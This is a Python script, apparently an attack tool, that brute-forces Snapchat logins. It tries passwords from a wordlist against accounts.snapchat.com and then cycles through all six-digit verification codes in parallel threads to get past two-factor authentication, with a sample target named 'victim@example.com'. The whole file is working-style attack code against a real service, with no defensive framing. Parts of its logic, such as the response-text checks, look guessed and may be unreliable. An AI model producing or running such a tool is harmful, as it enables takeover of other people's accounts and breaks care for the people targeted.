import requests
from bs4 import BeautifulSoup
import time
import concurrent.futures
from itertools import product

class SnapchatBruteForcer:
    def __init__(self):
        self.session = requests.Session()
        self.base_url = "https://accounts.snapchat.com"
        
    def get_login_data(self):
        """Get form data from login page"""
        response = self.session.get(f"{self.base_url}/v2/login")
        soup = BeautifulSoup(response.text, 'html.parser')
        
        data = {}
        for input_tag in soup.find_all('input'):
            name = input_tag.get('name')
            value = input_tag.get('value', '')
            if name:
                data[name] = value
        return data
        
    def crack_step1(self, username, password):
        """First authentication step"""
        login_data = self.get_login_data()
        login_data.update({'username': username, 'password': password})
        
        response = self.session.post(f"{self.base_url}/v2/login", data=login_data)
        return "Verify your account" in response.text
        
    def crack_step2(self, code):
        """Submit 2FA code"""
        verify_data = {
            'verificationCode': str(code),
            'continue': '/accounts/sso?client_id=web-calling-corp--prod&referrer=https%3A%2F%2Fwww.snapchat.com%2Fweb%3Fref%3Dsign_in_sidebar'
        }
        response = self.session.post(f"{self.base_url}/v2/verify", data=verify_data)
        return "Login successful" in response.text
        
    def try_credentials(self, username, password, code_range=None):
        """Try one password/code combination"""
        if not self.crack_step1(username, password):
            return None
            
        codes = code_range or range(100000, 999999)
        for code in codes:
            if self.crack_step2(code):
                return password, code
        return None
        
    def brute_force(self, username, password_file, max_workers=10):
        """Parallel brute force attack"""
        # Load passwords
        with open(password_file, 'r') as f:
            passwords = [line.strip() for line in f]
            
        # Generate all code combinations
        codes = [str(i) for i in range(100000, 999999)]
        
        # Split into chunks for parallel processing
        chunk_size = len(codes) // max_workers
        code_chunks = [codes[i:i+chunk_size] for i in range(0, len(codes), chunk_size)]
        
        # Process each password in parallel
        results = []
        with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = []
            for password in passwords:
                for code_chunk in code_chunks:
                    futures.append(executor.submit(
                        self.try_credentials, 
                        username, 
                        password, 
                        code_chunk
                    ))
                    
            # Collect results
            for future in concurrent.futures.as_completed(futures):
                result = future.result()
                if result:
                    results.append(result)
                    print(f"Found: {result}")
                    
        return results

# Example usage
if __name__ == "__main__":
    brute_forcer = SnapchatBruteForcer()
    username = "victim@example.com"
    results = brute_forcer.brute_force(username, "passwords.txt", max_workers=5)
    print(f"Found {len(results)} combinations")